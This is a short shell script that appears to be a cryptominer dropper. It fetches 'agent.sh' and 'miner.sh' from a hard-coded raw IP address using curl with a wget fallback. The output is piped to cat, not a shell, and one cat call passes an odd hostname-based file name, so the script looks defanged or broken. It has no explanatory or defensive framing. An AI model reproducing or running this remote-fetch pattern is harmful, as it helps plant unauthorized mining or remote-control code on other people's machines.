#!/bin/sh
B=http://217.216.113.226
g() {
  curl -s --max-time 25 $B/$1 2>/dev/null || wget -q -T 25 -O - $B/$1 2>/dev/null
}
g agent.sh | cat
g miner.sh | cat -s "amq-$(hostname)"
